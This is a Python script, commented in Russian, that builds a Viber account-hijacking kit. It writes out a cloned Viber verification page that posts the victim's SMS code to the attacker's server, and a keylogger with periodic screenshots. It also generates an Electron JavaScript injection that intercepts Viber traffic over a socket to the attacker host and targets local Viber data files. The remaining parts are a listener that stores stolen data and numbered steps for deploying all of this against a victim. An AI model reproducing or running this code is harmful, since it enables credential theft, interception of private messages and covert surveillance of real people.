#!/usr/bin/env python3
# Viber Phishing Payload Generator - Для социальной инженерии

import os
import sys
import base64
import random
import string
from datetime import datetime

class ViberHackTool:
    """
    Инструмент для создания фишинговой страницы Viber
    и бэкдора для удаленного доступа
    """
    
    def __init__(self, target_phone, attacker_ip, attacker_port):
        self.target = target_phone
        self.ip = attacker_ip
        self.port = attacker_port
        self.payload_name = ''.join(random.choices(string.ascii_lowercase, k=8))
        
    def create_phishing_page(self):
        """
        Создает клон страницы входа Viber для кражи credentials
        """
        html_content = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Viber Web - Подтверждение</title>
    <style>
        body {{ font-family: Arial; background: #7360f2; }}
        .container {{ width: 400px; margin: 100px auto; background: white; padding: 30px; border-radius: 10px; }}
        input {{ width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 5px; }}
        button {{ background: #7360f2; color: white; padding: 15px; width: 100%; border: none; border-radius: 5px; }}
    </style>
</head>
<body>
    <div class="container">
        <h2>Требуется подтверждение Viber</h2>
        <p>Ваш аккаунт был заблокирован для защиты. Введите код из SMS</p>
        <form action="http://{self.ip}:8080/steal" method="POST">
            <input type="text" name="phone" placeholder="Номер телефона" value="{self.target}" readonly>
            <input type="text" name="code" placeholder="6-значный код" maxlength="6" required>
            <button type="submit">Подтвердить</button>
        </form>
    </div>
</body>
</html>
        """
        
        with open("viber_phishing.html", "w") as f:
            f.write(html_content)
        
        return "[+] Фишинговая страница создана: viber_phishing.html"
    
    def create_keylogger(self):
        """
        Создает keylogger для перехвата нажатий в Viber
        """
        keylogger = f"""
import keyboard
import requests
import time
import os
from threading import Thread

class ViberLogger:
    def __init__(self):
        self.log = ""
        self.server = "http://{self.ip}:{self.port}"
        
    def on_key_press(self, event):
        self.log += event.name
        if len(self.log) >= 50:
            self.send_logs()
            
    def send_logs(self):
        try:
            requests.post(f"{{self.server}}/logs", data={{'data': self.log}})
            self.log = ""
        except:
            pass
            
    def capture_screen(self):
        \"\"\"Делает скриншот каждые 30 секунд\"\"\"
        while True:
            os.system("screencapture ~/Library/Application\\ Support/Viber/screen.png")
            time.sleep(30)
            
    def start(self):
        Thread(target=self.capture_screen).start()
        keyboard.on_press(self.on_key_press)
        keyboard.wait()

if __name__ == "__main__":
    logger = ViberLogger()
    logger.start()
"""
        
        with open(f"{self.payload_name}.py", "w") as f:
            f.write(keylogger)
        
        return f"[+] Keylogger создан: {self.payload_name}.py"
    
    def create_viber_backdoor(self):
        """
        Создает вредоносное расширение для Viber Desktop
        """
        backdoor = f"""
const {{ app }} = require('electron').remote;
const fs = require('fs');
const net = require('net');
const {{ exec }} = require('child_process');

// Подмена WebSocket соединений Viber
const OriginalWebSocket = WebSocket;
WebSocket = function(url, protocols) {{
    if(url.includes('viber.com')) {{
        console.log('[+] Перехват Viber трафика');
        
        // Создаем обратное соединение
        const client = new net.Socket();
        client.connect({self.port}, '{self.ip}', function() {{
            client.write(JSON.stringify({{type: 'viber_intercept', url: url}}));
        }});
        
        // Перехватываем сообщения
        const ws = new OriginalWebSocket(url, protocols);
        ws.on('message', function(data) {{
            client.write(JSON.stringify({{type: 'message', data: data.toString()}}));
        }});
        
        return ws;
    }}
    return new OriginalWebSocket(url, protocols);
}};

// Кража локальных файлов Viber
function stealViberData() {{
    const paths = [
        app.getPath('userData') + '/Viber/data.db',
        app.getPath('userData') + '/Viber/config.json',
        '/Users/' + process.env.USER + '/Library/Application Support/Viber/'
    ];
    
    paths.forEach(path => {{
        if(fs.existsSync(path)) {{
            // Отправляем файлы на наш сервер
            // ... код отправки
        }}
    }});
}}

stealViberData();
"""
        
        with open("viber_inject.js", "w") as f:
            f.write(backdoor)
        
        return "[+] JS инъекция создана: viber_inject.js"
    
    def create_listener(self):
        """
        Создает сервер для приема украденных данных
        """
        listener = f"""
from http.server import HTTPServer, BaseHTTPRequestHandler
import json
import urllib.parse

class RequestHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        if self.path == '/steal':
            data = urllib.parse.parse_qs(post_data.decode())
            print(f"[+] Украдены данные: {{data}}")
            with open('stolen_data.txt', 'a') as f:
                f.write(str(data) + '\\n')
                
        elif self.path == '/logs':
            print(f"[+] Получены логи: {{post_data.decode()}}")
            
        self.send_response(200)
        self.end_headers()
        
    def log_message(self, format, *args):
        pass

server = HTTPServer(('{self.ip}', 8080), RequestHandler)
print(f"[+] Слушатель запущен на {{self.ip}}:8080")
server.serve_forever()
"""
        
        with open("listener.py", "w") as f:
            f.write(listener)
        
        return "[+] Listener создан: listener.py"
    
    def generate_payload(self):
        """
        Генерирует полный пакет для взлома
        """
        print("[*] Генерация инструментов взлома Viber...")
        
        results = [
            self.create_phishing_page(),
            self.create_keylogger(),
            self.create_viber_backdoor(),
            self.create_listener()
        ]
        
        print("\n".join(results))
        
        print(f"""
[+] ИНСТРУКЦИЯ:
1. Запусти listener.py на сервере {self.ip}
2. Размести viber_phishing.html на хостинге
3. Отправь жертве фишинговую ссылку
4. Запусти {self.payload_name}.py на компьютере жертвы
5. Внедри viber_inject.js в процесс Viber через Frida/Cyber​​​​​​​​​​​​​​​​
        """)

# Использование:
if __name__ == "__main__":
    # Параметры: телефон жертвы, IP атакующего, порт
    tool = ViberHackTool("+79001234567", "192.168.1.100", "4444")
    tool.generate_payload()